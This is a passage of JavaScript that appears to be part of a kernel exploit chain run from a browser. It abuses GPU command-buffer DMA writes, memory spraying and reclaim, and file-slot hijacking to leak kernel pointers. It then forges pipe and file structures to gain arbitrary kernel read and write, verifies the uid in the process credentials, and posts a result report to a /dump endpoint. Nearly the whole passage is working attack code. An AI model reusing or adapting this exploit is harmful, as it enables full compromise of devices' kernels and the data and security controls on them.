            rpipe: '0x' + rpipe_ptr.toString(16),
            fcred: '0x' + pipe_cred.toString(16),
            pipeBuf: '0x' + pipe_buf.toString(16),
            pipePair: '0x' + pipe_pair.toString(16),
            krReadOk: kr_read_ok,
            krWriteOk: kr_write_ok,
            credCheckOk: cred_check_ok,
            getuid: uid_after,
            ucredUid: ucred_uid,
            readTestQ: '0x' + read_test_q.toString(16),
            lastRdRv: last_read_rv,
            lastWrRv: last_write_rv,
          };
          let postOk = false;
          try {
            const xhr = new XMLHttpRequest();
            xhr.open('POST', `/dump?id=krw_${Date.now()}&kind=result&part=0`, false);
            xhr.send(JSON.stringify(report));
            postOk = true;
          } catch (pe) {
            beacon('K10-POST-ERR', String(pe).slice(0, 80));
          }
          const passV = verdictLabel === 'KERNEL_RW_OK' || verdictLabel.startsWith('P730_STALE_WRITE_OK');
          return { done: true, verdict: verdictLabel, kind: passV ? 'pass' : 'fail' };
        });
      let pending_restore = null;
      const failEarly = (code) => {
        beacon('K10-FAIL-EARLY', code);
        note('FAIL:' + code);
        const dirty = dirty_slots.slice();
        dirty_slots = [];
        tasks.length = task_index + 1;
        if (pending_restore) {
          const pr = pending_restore;
          pending_restore = null;
          tasks.push(writeSlotFastTask(pr.va, pr.fp));
        } else if (active_entry_va && active_sample_q0) {
          tasks.push(writeSlotFastTask(active_entry_va, active_sample_q0));
        }
        if (s4SlotC && s4SlotC !== s4SlotB) tasks.push(writeSlotFastTask(s4SlotC, s4SlotCOrig || pipe_fp));
        for (let i = 0; i < dirty.length; i += 10) tasks.push(makeGpuWriteManyTask(dirty.slice(i, i + 10)));
        tasks.push(makeDisarmTask(), makeReportTask('KRW_FAIL_' + code));
      };
      const buildFakePayload = (stageOff, fakePipeKva, targetKaddr, isWrite, len) => {
        const pipe = stageOff + 0x200;
        for (let i = 0; i < 0x400; i++) stage_raw[stageOff + i] = 0;
        putQ(stageOff + 0x00, fakePipeKva);
        putQ(stageOff + 0x08, pipe_ops);
        putQ(stageOff + 0x10, pipe_cred);
        putU32(stageOff + 0x20, 3);
        putU32(stageOff + 0x24, 3);
        putU32(stageOff + 0x28, 1);
        putU32(pipe + 0x00, isWrite ? 0 : len);
        putU32(pipe + 0x04, isWrite ? 0 : len);
        putU32(pipe + 0x08, 0);
        putU32(pipe + 0x0c, 0x4000);
        putQ(pipe + 0x10, targetKaddr);
        putQ(pipe + 0xe0, fakePipeKva);
        putQ(pipe + 0xe8, pipe_pair);
        putU32(pipe + 0xf0, 0);
        putU32(pipe + 0xf8, 1);
      };
      const krw_krreadtasks = (targetKaddr, len, dstStageOff) => {
        const bufOff = pipe_write_count * 0x400;
        pipe_write_count++;
        const fakeFileKva = pipe_buf + BigInt(bufOff);
        const fakePipeKva = fakeFileKva + 0x200n;
        return [
          batchTask([{ sysno: 4, args: [pipe_wfd, stage.backing + 0x15000, 0x400] }], {
            pre: () => buildFakePayload(0x15000, fakePipeKva, targetKaddr, false, len),
          }),
          writeSlotVaTask(active_entry_va, fakeFileKva),
          jsTask(() => {
            for (let i = 0; i < len; i++) stage_raw[dstStageOff + i] = 0x77;
            return null;
          }),
          sysTask(
            3,
            [hit_fd, stage.backing + dstStageOff, len, 0, 0, 0],
            (t) => {
              last_read_rv = Number(BigInt.asIntN(64, t.result));
            },
            null,
            true,
            1,
          ),
        ];
      };
      const krw_krwritetasks = (targetKaddr, srcStageOff, len) => {
        const bufOff = pipe_write_count * 0x400;
        pipe_write_count++;
        const fakeFileKva = pipe_buf + BigInt(bufOff);
        const fakePipeKva = fakeFileKva + 0x200n;
        return [
          batchTask([{ sysno: 4, args: [pipe_wfd, stage.backing + 0x15000, 0x400] }], {
            pre: () => buildFakePayload(0x15000, fakePipeKva, targetKaddr, true, len),
          }),
          writeSlotVaTask(active_entry_va, fakeFileKva),
          sysTask(
            4,
            [hit_fd, stage.backing + srcStageOff, len, 0, 0, 0],
            (t) => {
              last_write_rv = Number(BigInt.asIntN(64, t.result));
            },
            null,
            true,
            1,
          ),
        ];
      };
      const leakWordTasks = (P, cb) => [
        writeSlotVaTask(active_entry_va, P - 0x24n),
        sysTask(
          92,
          [hit_fd, 3, 0],
          (t) => {
            if (!t.ok) {
              leak_cap_ok = false;
              return;
            }
            cb(Number(t.result & 0xffffffffn) >>> 0);
          },
          null,
          false,
          3,
        ),
      ];
      const leakPtrRobustTasks = (P, cb, label, attempt) => {
        attempt = attempt || 0;
        const capRetry = () => {
          if (attempt < 2) {
            note(`LEAK_CAP retry ${attempt + 1}/2 ${label}`);
            tasks.splice(task_index + 1, 0, ...leakPtrRobustTasks(P, cb, label, attempt + 1));
          } else failEarly('LEAK_CAP_MISS');
        };
        leak_cap_ok = true;
        let hiRaw = 0;
        const tHi = leakWordTasks(P + 3n, (w) => {
          hiRaw = w;
        });
        tHi.push(
          jsTask(() => {
            if (active_entry_va === 0) return null;
            if (!leak_cap_ok) {
              capRetry();
              return null;
            }
            const hiDec = krw_dec(hiRaw);
            const hp3 = hiDec & 0xff;
            const high32 =
              (0xff000000 |
                (((hiDec >>> 24) & 0xff) << 16) |
                (((hiDec >>> 16) & 0xff) << 8) |
                ((hiDec >>> 8) & 0xff)) >>>
              0;
            if (high32 !== 0xffffffff && high32 !== 0) {
              let loRaw = 0;
              tasks.splice(
                task_index + 1,
                0,
                ...leakWordTasks(P, (w) => {
                  loRaw = w;
                }),
                jsTask(() => {
                  if (active_entry_va === 0) return null;
                  if (!leak_cap_ok) {
                    capRetry();
                    return null;
                  }
                  const lo = krw_decptrlow(loRaw);
                  const h3 = krw_dechigh3(hiRaw, (lo >>> 24) & 0xff);
                  const ptr = joinPtr(lo, h3);
                  cb(ptr);
                  note(
                    `${label}=0x${ptr.toString(16)} (mode=aligned hiRaw=0x${hiRaw.toString(16)} loRaw=0x${loRaw.toString(16)})`,
                  );
                  return null;
                }),
              );
            } else if (high32 === 0xffffffff && hiDec !== 0xffffffff) {
              let shRaw = 0;
              tasks.splice(
                task_index + 1,
                0,
                ...leakWordTasks(P - 1n, (w) => {
                  shRaw = w;
                }),
                jsTask(() => {
                  if (active_entry_va === 0) return null;
                  if (!leak_cap_ok) {
                    capRetry();
                    return null;
                  }
                  const sh = krw_dec(shRaw);
                  const s0 = (sh >>> 8) & 0xff,
                    s1 = (sh >>> 16) & 0xff,
                    s2 = (sh >>> 24) & 0xff;
                  const loSyn = (s0 | (s1 << 8) | (s2 << 16) | (hp3 << 24)) >>> 0;
                  const ptr = joinPtr(loSyn, hiDec);
                  cb(ptr);
                  note(
                    `${label}=0x${ptr.toString(16)} (mode=shifted hiRaw=0x${hiRaw.toString(16)} shRaw=0x${shRaw.toString(16)})`,
                  );
                  return null;
                }),
              );
            } else {
              note(`${label} UNSAFE hiDec=0x${hiDec.toString(16)}`);
              cb(0n);
            }
            return null;
          }),
        );
        return tHi;
      };
      const s4BufA = 0x15400,
        s4WrSrc = 0x15b00,
        s4SfPageBuf = 0x14000;
      let s4RootOk = false,
        s4SfOk = false,
        s4SbOk = false,
        ourUcredGlobal = 0n;
      let krwInfo = null,
        s4StepOut = null;
      let s5LastCall = null,
        s5JitshmOk = false;
      const S5_RX_VA = 0x650000000,
        S5_RW_VA = 0x650010000,
        S5_MARK_OFF = 0x15e00;

      const buildBridge = () => ({
        stage,
        stageRaw: stage_raw,
        stageView: stage_view,
        batchTask,
        jsTask,
        sysTask,
        writeSlotFastTask,
        buildFakePayload,
        makeDisarmTask,
        putQ,
        putU32,
        q64at,
        u32at,
        lkbBase: ctxLkb,
        memcpyAddr: ctxMemcpyAddr,
        memsetAddr: ctxMemsetAddr,
        pipeOps: () => pipe_ops,
        slotEntryVa: () => active_entry_va,
        scratchAddr: () => scratch_addr,
        pipeBuf: () => pipe_buf,
        pipeRfd: () => pipe_rfd,
        pipeWfd: () => pipe_wfd,
        hitFd: () => hit_fd,
        cmdVa: () => cmd_va,
        gcFd: () => gc_fd,
        krReadOk: () => kr_read_ok,
        krWriteOk: () => kr_write_ok,
        pipeWriteCount: () => pipe_write_count,
        setPipeWriteCount: (n) => {
          pipe_write_count = n;
        },
        restoreSlotTask: () => writeSlotVaTask(active_entry_va, active_sample_q0),
        resetTimerBudget: () => {
          start_ms = Date.now();
          time_aborted = false;
        },
        spliceNext: (list) => tasks.splice(task_index + 1, 0, ...list),
        logNote: note,
      });

      const buildRwVerifyTasks = () => {
        const out = [];

        out.push(...krw_krreadtasks(pipe_buf, 0x40, 0x15400));
        out.push(
          jsTask(() => {
            const q0 = q64at(0x15400),
              q1 = q64at(0x15408);
            const exp0 = pipe_buf + 0x200n;
            read_test_q = q0;
            kr_read_ok = q0 === exp0 && q1 === pipe_ops;
            note(
              `krReadOk=${kr_read_ok} rdRv=${last_read_rv} got0=0x${q0.toString(16)} exp0=0x${exp0.toString(16)} got1=0x${q1.toString(16)}`,
            );
            return null;
          }),
        );

        const writeTarget = pipe_buf + 0x3000n;
        out.push(
          jsTask(() => {
            for (let i = 0; i < 0x40; i++) stage_raw[0x15700 + i] = 0;
            for (let k = 0; k < 8; k++) putQ(0x15700 + k * 8, 0xdeadbeefcafebaben);
            return null;
          }),
        );
        out.push(...krw_krwritetasks(writeTarget, 0x15700, 0x40));
        out.push(...krw_krreadtasks(writeTarget, 0x40, 0x15500));
        out.push(
          sysTask(
            24,
            [0, 0, 0, 0, 0, 0],
            (t) => {
              uid_after = Number(t.result & 0xffffffffn);
            },
            null,
            false,
          ),
        );
        out.push(...krw_krreadtasks(pipe_cred, 0x40, 0x15600));
        out.push(
          jsTask(() => {
            kr_write_ok = true;
            for (let i = 0; i < 0x40; i += 8)
              if (q64at(0x15500 + i) !== 0xdeadbeefcafebaben) kr_write_ok = false;
            write_test_got = q64at(0x15500);
            ucred_uid = u32at(0x15600 + 4);
            cred_check_ok = kr_read_ok && uid_after >= 0 && ucred_uid === uid_after;
            note(
              `krWriteOk=${kr_write_ok} wrRv=${last_write_rv} rdBackRv=${last_read_rv} got0=0x${write_test_got.toString(16)} ucredUid=${ucred_uid} getuid=${uid_after} credCheckOk=${cred_check_ok}`,
            );
            dirty_slots = [];

            const nextTasks =
              kr_read_ok && kr_write_ok && typeof env.onKrwReady === 'function'
                ? env.onKrwReady(buildBridge())
                : null;
            if (nextTasks && nextTasks.length) {
              tasks.splice(task_index + 1, 0, ...nextTasks);
            } else {
              tasks.splice(
                task_index + 1,
                0,
                writeSlotVaTask(active_entry_va, active_sample_q0),
                makeDisarmTask(),
                makeReportTask(kr_read_ok && kr_write_ok ? 'KERNEL_RW_OK' : 'KRW_PARTIAL'),
              );
            }

            return null;
          }),
        );
        return out;
      };
      const leakPtrStep = (pOrFn, cb, label) =>
        jsTask(() => {
          const P = typeof pOrFn === 'function' ? pOrFn() : pOrFn;
          tasks.splice(task_index + 1, 0, ...leakPtrRobustTasks(P, cb, label));
          return null;
        });
      const writeSlotVaTask = (va, valBig) => writeSlotFastTask(va, valBig);
      function p730WriteQwordsOps(pairs) {
        const cmdP = 0x600000000,
          cmdVa = cmd_va;
        for (let j = 0; j < pairs.length; j++) putQ(0x12000 + j * 8, BigInt(pairs[j].valBig));
        for (let j = 0; j < pairs.length; j++) {
          const o = 0x10000 + j * 0x1c,
            src = cmdVa + 0x10000 + j * 8,
            dst = Number(pairs[j].dstVa);
          putU32(o + 0x00, 0xc0055002);
          putU32(o + 0x04, 0x8c00c000);
          putU32(o + 0x08, src % 4294967296);
          putU32(o + 0x0c, Math.floor(src / 4294967296));
          putU32(o + 0x10, dst % 4294967296);
          putU32(o + 0x14, Math.floor(dst / 4294967296));
          putU32(o + 0x18, 8);
        }
        putU32(0x15900, 0xc0023f00);
        putU32(0x15904, cmdP % 4294967296);
        putU32(0x15908, Math.floor(cmdP / 4294967296));
        putU32(0x1590c, pairs.length * 7);
        putU32(0x15940, 0);
        putU32(0x15944, 1);
        putQ(0x15948, stage.backing + 0x15900);
        return [
          { fn: ctxMemcpyAddr, args: [cmdVa + 0x10000, stage.backing + 0x12000, pairs.length * 8] },
          { fn: ctxMemcpyAddr, args: [cmdP, stage.backing + 0x10000, pairs.length * 0x1c] },
          { sysno: 54, args: [gc_fd, 0xc0108102, stage.backing + 0x15940, 0, 0, 0] },
          { sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] },
        ];
      }
      function writeFastTasks(pairs) {
        const out = [];
        for (let i = 0; i < pairs.length; i += 150) {
          const sl = pairs.slice(i, i + 150);
          const t = batchTask([], {});
          t.pre = () => {
            t.ops = p730WriteQwordsOps(sl);
          };
          out.push(t);
        }
        return out;
      }
      function writeSlotFastTask(va, valBig) {
        return writeFastTasks([{ dstVa: Number(va), valBig: BigInt(valBig) }])[0];
      }
      function readQFastTask(srcVa, dstStageOff) {
        const t = batchTask([], {});
        t.pre = () => {
          const cmdP = 0x600000000,
            dst = cmd_va + 0x8000,
            src = Number(srcVa);
          const ws = [
            0xc0055002,
            0x8c00c000,
            src % 4294967296,
            Math.floor(src / 4294967296),
            dst % 4294967296,
            Math.floor(dst / 4294967296),
            8,
          ];
          for (let j = 0; j < 7; j++) putU32(0x10000 + j * 4, ws[j]);
          putU32(0x15900, 0xc0023f00);
          putU32(0x15904, cmdP % 4294967296);
          putU32(0x15908, Math.floor(cmdP / 4294967296));
          putU32(0x1590c, 7);
          putU32(0x15940, 0);
          putU32(0x15944, 1);
          putQ(0x15948, stage.backing + 0x15900);
          t.ops = [
            { fn: ctxMemcpyAddr, args: [cmdP, stage.backing + 0x10000, 0x1c] },
            { sysno: 54, args: [gc_fd, 0xc0108102, stage.backing + 0x15940, 0, 0, 0] },
            { sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] },
            { fn: ctxMemcpyAddr, args: [stage.backing + dstStageOff, dst, 8] },
          ];
        };
        return t;
      }
      const runFullP730Krw = () => {
        const VLEN = 128 * 0x4000;
        const cmdP = 0x600000000,
          dstP = 0x600010000,
          vVaP = 0x600d00000;
        let pvFd = -1,
          mlRv = -1,
          warmPat = 0;
        victim_va = vVaP;

        const makeBulkReadTask = () => {
          const bulkT = batchTask([], {});
          bulkT.pre = () => {
            for (let i = 0; i < 128; i++) {
              const o = 0x10000 + i * 0x1c,
                src = vVaP + i * 0x4000,
                dst = dstP + i * 0x4000;
              putU32(o + 0x00, 0xc0055002);
              putU32(o + 0x04, 0x8c00c000);
              putU32(o + 0x08, src % 4294967296);
              putU32(o + 0x0c, Math.floor(src / 4294967296));
              putU32(o + 0x10, dst % 4294967296);
              putU32(o + 0x14, Math.floor(dst / 4294967296));
              putU32(o + 0x18, 0x4000);
            }
            putU32(0x15900, 0xc0023f00);
            putU32(0x15904, cmdP % 4294967296);
            putU32(0x15908, Math.floor(cmdP / 4294967296));
            putU32(0x1590c, 128 * 7);
            putU32(0x15940, 0);
            putU32(0x15944, 1);
            putQ(0x15948, stage.backing + 0x15900);
            bulkT.ops = [
              { fn: ctxMemcpyAddr, args: [cmdP, stage.backing + 0x10000, 128 * 0x1c] },
              { sysno: 54, args: [gc_fd, 0xc0108102, stage.backing + 0x15940, 0, 0, 0] },
              { sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] },
            ];
          };
          return bulkT;
        };

        const bulkScanTasks = (onChunk) => {
          const seq = [makeBulkReadTask()];
          for (let b = 0; b < 128; b += 2) {
            const cT = batchTask([], {
              pre: () => {
                const n = Math.min(2, 128 - b);
                const ops = [];
                for (let j = 0; j < n; j++)
                  ops.push({
                    fn: ctxMemcpyAddr,
                    args: [stage.backing + 0xb000 + j * 0x4000, dstP + (b + j) * 0x4000, 0x4000],
                  });
                cT.ops = ops;
              },
              post: () => onChunk(b, 0xb000),
            });
            seq.push(cT);
          }
          return seq;
        };

        const buildLeak1Seq = () => {
          const seq = [];
          pipe_ops = 0n;
          pipe_cred = 0n;
          pipe_data = 0n;
          seq.push(
            leakPtrStep(
              pipe_fp + 8n,
              (p) => {
                pipe_ops = p;
              },
              'pipeOps',
            ),
          );
          seq.push(
            leakPtrStep(
              pipe_fp + 0x10n,
              (p) => {
                pipe_cred = p;
              },
              'fcred',
            ),
          );
          seq.push(
            leakPtrStep(
              pipe_fp,
              (p) => {
                pipe_data = p;
              },
              'rpipe',
            ),
          );
          seq.push(
            jsTask(() => {
              if (!isKptr(pipe_ops) || !isKptr(pipe_cred) || !isKptr(pipe_data)) {
                if (leak1_retry < 2) {
                  leak1_retry++;
                  note('LEAK1_BAD retry ' + leak1_retry);
                  tasks.splice(task_index + 1, 0, ...buildLeak1Seq());
                } else failEarly('LEAK1_BAD');
                return null;
              }
              rpipe_ptr = pipe_data;
              return null;
            }),
          );
          seq.push(
            leakPtrStep(
              () => pipe_data + 0xe8n,
              (p) => {
                pipe_pair = p;
              },
              'pipePair',
            ),
          );
          seq.push(
            leakPtrStep(
              () => rpipe_ptr + 0x10n,
              (p) => {
                pipe_buf = p;
              },
              'pipeBuf',
            ),
          );
          seq.push(
            jsTask(() => {
              note(
                `pipe summary ops=0x${pipe_ops.toString(16)} rpipe=0x${rpipe_ptr.toString(16)} buf=0x${pipe_buf.toString(16)} pair=0x${pipe_pair.toString(16)} cred=0x${pipe_cred.toString(16)}`,
              );
              if (!isKptr(pipe_pair) || !isKptr(pipe_buf)) {
                failEarly('LEAK2_BAD');
                return null;
              }
              pipe_write_count = 0;
              tasks.splice(task_index + 1, 0, ...buildRwVerifyTasks());
              return null;
            }),
          );
          return seq;
        };
        const startLeaksFromPipeR = () => {
          tasks.splice(task_index + 1, 0, ...buildLeak1Seq());
        };

        const afterReclaimStart = () => {
          scan_entries = [];
          const seen = new Set();
          let stPat41 = 0,
            stZero = 0,
            stKptr = 0,
            stTot = 0;
          const scanSeq = bulkScanTasks((bStart, stBase) => {
            const qn = 0x8000 / 8;
            for (let q = 0; q < qn; q++) {
              const vv = q64at(stBase + q * 8);
              stTot++;
              if (vv === 0x4141414141414141n) stPat41++;
              else if (vv === 0n) stZero++;
              if (isKptr(vv)) stKptr++;
            }
            for (let q = 0; q < qn - 2; q++) {
              const q8 = q64at(stBase + q * 8 + 8),
                q10 = q64at(stBase + q * 8 + 0x10);
              if (q8 !== 0x20007ffffffffffn || q10 !== 0x4000000001fffffn) continue;
              const q0 = q64at(stBase + q * 8);
              if (!isKptr(q0)) continue;
              const byteInV = bStart * 0x4000 + q * 8;
              const slotVa = vVaP + byteInV;
              if (seen.has(slotVa)) continue;
              seen.add(slotVa);
              scan_entries.push({ slotVa, co: byteInV, q0 });
            }
          });
          scanSeq.push(
            jsTask(() => {
              const qModeH = new Map();
              for (const e of scan_entries)
                qModeH.set(e.q0.toString(16), (qModeH.get(e.q0.toString(16)) || 0) + 1);
              let bestK = '0',
                bestN = 0;
              for (const [k, n] of qModeH)
                if (n > bestN) {
                  bestN = n;
                  bestK = k;
                }
              shm_q0 = BigInt('0x' + bestK);
              note(
                `P730 KRW PAY entries=${scan_entries.length} shmQ0=0x${shm_q0.toString(16)} stats pat41=${stPat41} zero=${stZero} kptr=${stKptr}/${stTot}`,
              );
              if (scan_entries.length < 16) {
                failEarly('RECLAIM_MISS');
                return null;
              }
              startPipeSlotFind();
              return null;
            }),
          );
          tasks.splice(task_index + 1, 0, ...scanSeq);
        };

        const startPipeSlotFind = () => {
          let pipePRfd = -1,
            pipePWfd = -1,
            pipeFlags = -1,
            pipeBaseFl = -1;
          const candFds = [];
          for (let i = 0; i < 24; i++) candFds.push(40 + i * 95);
          const paySet = new Set(scan_entries.map((e) => e.slotVa));

          const pipeB = batchTask([{ sysno: 687, args: [stage.backing + 0x15880, 0, 0, 0, 0, 0] }], {
            pre: () => {
              stage_view.setInt32(0x15880, -1, true);
              stage_view.setInt32(0x15884, -1, true);
            },
          });

          const tryCand = (ci) => {
            if (ci >= candFds.length) {
              failEarly('SLOT_CLOSE_MISS');
              return;
            }
            const fdi = candFds[ci];
            const zeroed = [];
            const closeB = batchTask([{ sysno: 6, args: [fdi, 0, 0, 0, 0, 0] }]);
            const scanT = bulkScanTasks((bStart, stBase) => {
              if (zeroed.length) return;
              const qn = 0x8000 / 8;
              for (let q = 0; q < qn; q++) {
                const byteInV = bStart * 0x4000 + q * 8;
                const sv = vVaP + byteInV;
                if (!paySet.has(sv)) continue;
                if (q64at(stBase + q * 8) === 0n) zeroed.push(sv);
              }
            });

            const restoreDup = batchTask([{ sysno: 41, args: [pipePRfd, 0, 0, 0, 0, 0] }]);
            const after = jsTask(() => {
              note(`closeCand ci=${ci} fd=${fdi} zeroedSlots=${zeroed.length}`);
              if (!zeroed.length) {
                tryCand(ci + 1);
                return null;
              }
              const slotVa = zeroed[0];

              tasks.splice(
                task_index + 1,
                0,
                readQFastTask(slotVa, 0x15480),
                jsTask(() => {
                  pipeFlags = -1;
                  return null;
                }),
                sysTask(
                  92,
                  [fdi, 3, 0],
                  (t) => {
                    if (t.ok) pipeFlags = Number(t.result & 0xffffffffn) >>> 0;
                  },
                  null,
                  false,
                  2,
                ),
                jsTask(() => {
                  const gotFp = q64at(0x15480);
                  note(
                    `slot verify fd=${fdi} slotVa=0x${slotVa.toString(16)} gotFp=0x${gotFp.toString(16)} fcntl=0x${pipeFlags.toString(16)}`,
                  );
                  if (pipeFlags === -1 || !isKptr(gotFp) || pipeFlags === 9 || pipeFlags !== pipeBaseFl) {
                    tryCand(ci + 1);
                    return null;
                  }
                  hit_fd = fdi;
                  hit_val = pipeFlags;
                  active_entry_va = slotVa;
                  active_sample_q0 = gotFp;
                  pipe_fp = gotFp;
                  pipe_rfd = pipePRfd;
                  pipe_wfd = pipePWfd;
                  pipe_target_fd = fdi;
                  note(
                    `ANCHOR_PROVEN fd=${hit_fd} slotVa=0x${slotVa.toString(16)} pipeFp=0x${pipe_fp.toString(16)}`,
                  );
                  startLeaksFromPipeR();
                  return null;
                }),
              );
              return null;
            });
            tasks.splice(task_index + 1, 0, closeB, ...scanT, restoreDup, after);
          };

          tasks.splice(
            task_index + 1,
            0,
            pipeB,
            jsTask(() => {
              pipePRfd = stage_view.getInt32(0x15880, true);
              pipePWfd = stage_view.getInt32(0x15884, true);
              if (pipePRfd <= 0 || pipePWfd <= 0 || pipePRfd >= 4090 || pipePWfd >= 4090) {
                failEarly('PIPE_FD_RANGE_' + pipePRfd + '_' + pipePWfd);
                return null;
              }
              note(`pipe fds r=${pipePRfd} w=${pipePWfd}`);
              const measureBase = (att) => [
                sysTask(
                  92,
                  [pipePRfd, 3, 0],
                  (t) => {
                    if (t.ok) pipeBaseFl = Number(t.result & 0xffffffffn) >>> 0;
                  },
                  null,
                  false,
                  2,
                ),
                jsTask(() => {
                  if (pipeBaseFl !== -1) {
                    note(`pipeBaseFl=0x${pipeBaseFl.toString(16)}`);
                    tryCand(0);
                    return null;
                  }
                  if (att < 4) {
                    tasks.splice(task_index + 1, 0, ...measureBase(att + 1));
                    return null;
                  }
                  failEarly('PIPE_BASE_FL_MISS');
                  return null;
                }),
              ];
              tasks.splice(task_index + 1, 0, ...measureBase(0));
              return null;
            }),
          );
        };

        const tVic = openWithDiffTasks(
          () => [{ sysno: 482, args: [1, 0x202, 0x180, 0, 0, 0] }],
          (nw) => {
            pvFd = nw.length ? nw[0] : -1;
          },
        );
        tasks.splice(
          task_index + 1,
          0,
          ...tVic,
          jsTask(() => {
            note(`P730 full pvFd=${pvFd}`);
            if (pvFd <= 0) {
              failEarly('PV_FD_BAD');
              return null;
            }
            const seq = [
              batchTask([{ sysno: 480, args: [cmd_shm_fd, 0x40000, 0, 0, 0, 0] }]),
              batchTask(
                [
                  { sysno: 477, args: [cmd_va, 0x40000, 0x33, 0x11, cmd_shm_fd, 0] },
                  { sysno: 78, args: [cmd_va, 0x40000, stage.backing + 0xdb30, 0, 0, 0] },
                ],
                {
                  pre: () => {
                    stage_raw[0xdb30] = 0x55;
                  },
                  post: () => {
                    cmd_map_ok = stage_raw[0xdb30] !== 0x55;
                  },
                },
              ),
              batchTask([{ sysno: 480, args: [pvFd, VLEN, 0, 0, 0, 0] }]),
            ];
            const patPre = () => {
              for (let i = 0; i < 0x4000; i++) stage_raw[0x10000 + i] = 0x41;
            };
            for (let b = 0; b < 128; b += 24) {
              const ops = [];
              for (let k = 0; k < Math.min(24, 128 - b); k++)
                ops.push({ sysno: 4, args: [pvFd, stage.backing + 0x10000, 0x4000, 0, 0, 0] });
              seq.push(batchTask(ops, { pre: patPre }));
            }
            seq.push(
              batchTask(
                [
                  { sysno: 477, args: [cmdP, 0x10000, 0x13, 0x1012, -1n, 0] },
                  { sysno: 477, args: [dstP, 0x200000, 0x33, 0x1012, -1n, 0] },
                  { sysno: 477, args: [vVaP, VLEN, 0x11, 0x12, pvFd, 0] },
                  { sysno: 78, args: [vVaP, VLEN, stage.backing + 0xdb40, 0, 0, 0] },
                ],
                {
                  pre: () => {
                    for (let i = 0; i < 32; i++) stage_raw[0xdb40 + i] = 0x55;
                  },
                  post: () => {
                    let ch = 0;
                    for (let i = 0; i < 32; i++) if (stage_raw[0xdb40 + i] !== 0x55) ch++;
                    victim_map_ok = ch > 0;
                    note(`P730 full maps cmdOk=${cmd_map_ok} vicMinc=${ch}/32`);
                  },
                },
              ),
              sysTask(
                203,
                [vVaP, VLEN, 0, 0, 0, 0],
                (t) => {
                  mlRv = Number(t.result & 0xffffffffn);
                },
                null,
                true,
              ),
              makeBulkReadTask(),
            );

            const sampT = batchTask([], {});
            sampT.pre = () => {
              const ops = [];
              for (let k = 0; k < 16; k++)
                ops.push({
                  fn: ctxMemcpyAddr,
                  args: [stage.backing + 0x15400 + k * 0x10, dstP + k * 8 * 0x4000, 16],
                });
              sampT.ops = ops;
            };
            sampT.post = () => {
              warmPat = 0;
              for (let k = 0; k < 16; k++) if (q64at(0x15400 + k * 0x10) === 0x4141414141414141n) warmPat++;
            };
            seq.push(sampT);

            seq.push(batchTask([{ sysno: 687, args: [stage.backing + 0x15880, 0, 0, 0, 0, 0] }]));
            seq.push(
              jsTask(() => {
                const firstFd = Math.max(
                  stage_view.getInt32(0x15880, true),
                  stage_view.getInt32(0x15884, true),
                );
                const baseDups = Math.max(0, 1990 - (firstFd + 1));
                const gseq = [];
                for (let d = 0; d < baseDups; d += 24) {
                  const cnt = Math.min(24, baseDups - d),
                    ops = [];
                  for (let i = 0; i < cnt; i++) ops.push({ sysno: 41, args: [cmd_shm_fd, 0, 0, 0, 0, 0] });
                  gseq.push(batchTask(ops));
                }
                const openArr = new Uint8Array(2048);
                for (let s = 0; s < 2048; s += 23) {
                  const n = Math.min(23, 2048 - s);
                  const ft = batchTask([], {
                    pre: () => {
                      const ops = [{ fn: ctxMemsetAddr, args: [stage.backing + 0x10000, 0xaa, 23 * 0x100] }];
                      for (let i = 0; i < n; i++)
                        ops.push({
                          sysno: 189,
                          args: [s + i, stage.backing + 0x10000 + i * 0x100, 0, 0, 0, 0],
                        });
                      ft.ops = ops;
                    },
                    post: () => {
                      for (let i = 0; i < n; i++) {
                        const base = 0x10000 + i * 0x100;
                        let open = false;
                        for (let b2 = 0; b2 < 0x60; b2++)
                          if (stage_raw[base + b2] !== 0xaa) {
                            open = true;
                            break;
                          }
                        openArr[s + i] = open ? 1 : 0;
                      }
                    },
                  });
                  gseq.push(ft);
                }
                gseq.push(
                  jsTask(() => {
                    let openCnt = 0;
                    for (let i = 0; i < 2048; i++) openCnt += openArr[i];
                    const needFill = 2048 - openCnt;
                    note(
                      `pre-grow warmPat=${warmPat}/16 ml=${mlRv} open0..2047=${openCnt} needFill=${needFill}`,
                    );
                    if (needFill < 0 || needFill > 2048 || warmPat < 8 || mlRv !== 0) {
                      failEarly('PREGROW_BAD');
                      return null;
                    }
                    const ft = [];
                    for (let d = 0; d < needFill; d += 24) {
                      const cnt = Math.min(24, needFill - d),
                        ops = [];
                      for (let i = 0; i < cnt; i++)
                        ops.push({ sysno: 41, args: [cmd_shm_fd, 0, 0, 0, 0, 0] });
                      ft.push(batchTask(ops));
                    }

                    let mpcRv = -1,
                      mpgRv = -1;
                    ft.push(
                      sysTask(
                        74,
                        [vVaP, VLEN, 0x13, 0, 0, 0],
                        (t) => {
                          mpcRv = Number(t.result & 0xffffffffn);
                        },
                        null,
                        true,
                        1,
                      ),
                    );
                    ft.push(
                      sysTask(
                        74,
                        [vVaP, VLEN, 0x33, 0, 0, 0],
                        (t) => {
                          mpgRv = Number(t.result & 0xffffffffn);
                        },
                        null,
                        true,
                        1,
                      ),
                    );
                    const crit = batchTask(
                      [
                        { sysno: 83, args: [0, stage.backing + 0xd600, 0, 0, 0, 0] },
                        { sysno: 480, args: [pvFd, 0, 0, 0, 0, 0] },
                        ...Array.from({ length: 22 }, () => ({
                          sysno: 41,
                          args: [cmd_shm_fd, 0, 0, 0, 0, 0],
                        })),
                      ],
                      {
                        pre: () => {
                          for (let i = 0; i < 0x20; i++) stage_raw[0xd600 + i] = 0;
                        },
                      },
                    );
                    ft.push(crit);

                    const extraOps = [];
                    for (let i = 0; i < 278; i++)
                      extraOps.push({ sysno: 41, args: [cmd_shm_fd, 0, 0, 0, 0, 0] });
                    for (let d = 0; d < extraOps.length; d += 24)
                      ft.push(batchTask(extraOps.slice(d, d + 24)));
                    ft.push(makeTimerTask(50));
                    ft.push(
                      jsTask(() => {
                        note(`reclaim done mpc=${mpcRv} mpg=${mpgRv} -> bulk PAY scan`);
                        afterReclaimStart();
                        return null;
                      }),
                    );
                    tasks.splice(task_index + 1, 0, ...ft);
                    return null;
                  }),
                );
                tasks.splice(task_index + 1, 0, ...gseq);
                return null;
              }),
            );
            tasks.splice(task_index + 1, 0, ...seq);
            return null;
          }),
        );
      };
      //#region Kernel R/W task queue
      tasks.push(
        batchTask([{ sysno: 477, args: [scratch_addr, 0x80000, 3, 0x5012, -1n, 0] }]),
